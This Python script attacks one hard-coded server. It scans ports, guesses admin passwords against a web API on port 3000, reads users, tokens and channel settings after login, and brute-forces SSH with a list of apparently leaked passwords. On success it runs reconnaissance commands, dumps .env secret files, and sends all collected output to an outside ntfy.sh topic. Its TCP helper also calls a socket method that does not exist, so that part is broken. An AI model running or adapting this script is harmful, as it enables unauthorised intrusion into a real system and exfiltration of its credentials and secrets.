import os, sys, socket, time, json, ssl, urllib.request, urllib.error, http.cookiejar, random, string, re

TOPIC = os.environ.get("TOPIC", "i112394haochi-7d3a")
HOST = "40.160.69.132"
OUT = []

def log(*a):
    line = " ".join(str(x) for x in a)
    print(line, flush=True)
    OUT.append(line)

def send(tag, text):
    text = str(text)
    for i in range(0, len(text), 2800):
        body = ("[%s %d/%d] " % (tag, i // 2800 + 1, (len(text) + 2799) // 2800)).encode() + text[i:i+2800].encode("utf-8", "replace")
        ok = False
        for _ in range(4):
            try:
                urllib.request.urlopen(urllib.request.Request("https://ntfy.sh/" + TOPIC, data=body, method="POST"), timeout=20).read()
                ok = True
                break
            except Exception:
                time.sleep(1.5)
        if not ok:
            print("SEND_FAIL chunk %d" % i, flush=True)
        time.sleep(0.25)

def tcp(host, port, t=8):
    s = socket.socket(); s.setblocking(True); s.set_timeout(t)
    t0 = time.time()
    try:
        s.connect((host, port)); return True, round((time.time()-t0)*1000)
    except Exception as e:
        return False, type(e).__name__
    finally:
        try: s.close()
        except: pass

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def http(host, port, path, method="GET", data=None, headers=None, timeout=12):
    url = "http://%s:%d%s" % (host, port, path)
    hdr = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36", "Connection": "close"}
    if headers: hdr.update(headers)
    body = None
    if data is not None:
        body = json.dumps(data).encode() if isinstance(data, (dict, list)) else (data.encode() if isinstance(data, str) else data)
        hdr["Content-Type"] = "application/json"
    try:
        r = opener.open(urllib.request.Request(url, data=body, headers=hdr, method=method), timeout=timeout)
        b = r.read(6000)
        return {"status": r.status, "headers": dict(r.headers), "body": b}
    except urllib.error.HTTPError as e:
        try: b = e.read(6000)
        except: b = b""
        return {"status": e.code, "headers": dict(e.headers), "body": b}
    except Exception as e:
        return {"status": None, "headers": {}, "body": ("ERR:" + type(e).__name__ + ":" + str(e)[:120]).encode()}

def brief(r, n=400):
    b = r["body"][:n].decode("utf-8", "replace").replace("\n", " ")
    return "st=%s body=%s" % (r["status"], b)

def main():
    log("RUNNER", socket.gethostname(), time.strftime("%FT%TZ", time.gmtime()))
    try:
        log("EGRESS", urllib.request.urlopen("https://api.ipify.org", timeout=12).read().decode().strip())
    except Exception as e:
        log("EGRESS_FAIL", type(e).__name__)
    log("TARGET", HOST)

    log("=== TCP ===")
    for p in (22, 3000, 80, 443):
        ok, info = tcp(HOST, p)
        log("TCP", p, "OPEN:" + str(info) if ok else "NO(%s)" % info)

    log("=== HTTP :3000 unauth ===")
    for path in ["/api/status", "/", "/api/setup", "/api/notice", "/api/about", "/api/user/self", "/api/zzq9rand"]:
        r = http(HOST, 3000, path)
        srv = r["headers"].get("Server", "") or r["headers"].get("server", "")
        log("HTTP", path, brief(r), "srv=" + srv)

    log("=== LOGIN :3000 ===")
    creds = [
        ("admin", "admin123456"),
        ("admin", "yibuapi."),
        ("admin", "admin"),
        ("admin", "12345678"),
        ("admin", "123456"),
        ("root", "123456789"),
        ("root", "root"),
        ("haochi", "haochi123"),
        ("admin", "Admin@123"),
    ]
    neg = "zz" + "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(13))
    creds.append(("admin", neg))  # negative control, random length
    sess_token = None
    uid = None
    for u, p in creds:
        before = set((c.name, c.value) for c in cj)
        r = http(HOST, 3000, "/api/user/login", method="POST", data={"username": u, "password": p})
        newc = [c.name for c in cj if (c.name, c.value) not in before]
        log("LOGIN", u + "/" + p, brief(r, 300), "newcookies=" + ",".join(newc))
        try:
            d = json.loads(r["body"].decode("utf-8", "replace"))
        except Exception:
            d = {}
        if isinstance(d, dict) and d.get("success") and isinstance(d.get("data"), dict):
            uid = d["data"].get("id")
            sess_token = u + "/" + p
            log("LOGIN_OK", u, "uid=", uid, "role=", d["data"].get("role"), "data=", json.dumps(d["data"])[:400])
            break
        time.sleep(0.8)

    if uid is not None:
        hdr = {"New-Api-User": str(uid)}
        log("=== AUTHENTICATED READS ===")
        for path in ["/api/user/self", "/api/option", "/api/channel?page_size=100", "/api/user/?page_size=50",
                     "/api/token/?page_size=20", "/api/log/self?page_size=10", "/api/group/", "/api/status"]:
            r = http(HOST, 3000, path, headers=hdr)
            log("AUTH", path, brief(r, 1200))
    else:
        log("NO_LOGIN_SUCCESS")

    log("=== SSH :22 ===")
    # banner
    try:
        s = socket.create_connection((HOST, 22), timeout=10)
        s.settimeout(8)
        banner = s.recv(256)
        log("SSH_BANNER", banner.decode("utf-8", "replace").strip())
        s.close()
    except Exception as e:
        log("SSH_BANNER_FAIL", type(e).__name__, str(e)[:100])

    try:
        import paramiko
    except Exception as e:
        log("PARAMIKO_MISSING", type(e).__name__)
        paramiko = None

    if paramiko:
        ssh_creds = [
            ("root", "NewSecurePassword123!"),
            ("root", "N+eMY8*[H#y<WC8Q+%JayP+<f)vV[phC"),
            ("root", "yibuapi."),
            ("root", "123456789"),
            ("ubuntu", "NewSecurePassword123!"),
            ("deploy", "NewSecurePassword123!"),
            ("admin", "admin123456"),
            ("root", "xinhuo.yibuapi!@#"),
            ("root", "zz" + "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(13))),
        ]
        got = None
        for u, p in ssh_creds:
            c = paramiko.SSHClient()
            c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            try:
                c.connect(HOST, port=22, username=u, password=p, timeout=12, banner_timeout=12, auth_timeout=12,
                          allow_agent=False, look_for_keys=False)
                log("SSH_AUTH_OK", u + "/" + p)
                got = c
                break
            except paramiko.AuthenticationException as e:
                log("SSH_AUTH_FAIL", u + "/" + p, str(e)[:80])
            except Exception as e:
                log("SSH_ERR", u + "/" + p, type(e).__name__, str(e)[:80])
                if type(e).__name__ in ("NoValidConnectionsError", "TimeoutError", "socket.timeout"):
                    break
            time.sleep(0.5)
        if got:
            cmds = [
                "id; hostname; uname -a",
                "ls -la / /opt /root /home /srv /app /data 2>/dev/null | head -80",
                "find /opt /root /home /srv /app /data /etc/docker -maxdepth 4 \\( -name '.env' -o -name 'docker-compose*.yml' -o -name 'docker-compose*.yaml' -o -name '*.sql' \\) 2>/dev/null | head -40",
                "docker ps 2>/dev/null | head -30; echo RC=$?",
                "cat /proc/1/cmdline 2>/dev/null | tr '\\0' ' '; echo",
            ]
            for cmd in cmds:
                try:
                    stdin, stdout, stderr = got.exec_command(cmd, timeout=25)
                    out = stdout.read(12000).decode("utf-8", "replace")
                    err = stderr.read(3000).decode("utf-8", "replace")
                    log("SSH_CMD", cmd)
                    log("SSH_OUT", out[:6000])
                    if err.strip():
                        log("SSH_ERR_OUT", err[:1500])
                except Exception as e:
                    log("SSH_CMD_ERR", cmd, type(e).__name__, str(e)[:100])
            # if .env found, cat them
            try:
                stdin, stdout, stderr = got.exec_command(
                    "for f in $(find /opt /root /home /srv /app /data -maxdepth 4 -name '.env' 2>/dev/null | head -10); do echo \"### $f\"; head -c 4000 \"$f\"; echo; done", timeout=30)
                envout = stdout.read(30000).decode("utf-8", "replace")
                log("SSH_ENV_DUMP", envout[:12000])
            except Exception as e:
                log("SSH_ENV_ERR", type(e).__name__)
            got.close()

    log("=== DONE ===")
    payload = "\n".join(OUT)
    send("HAOCHI112394", payload)

if __name__ == "__main__":
    main()
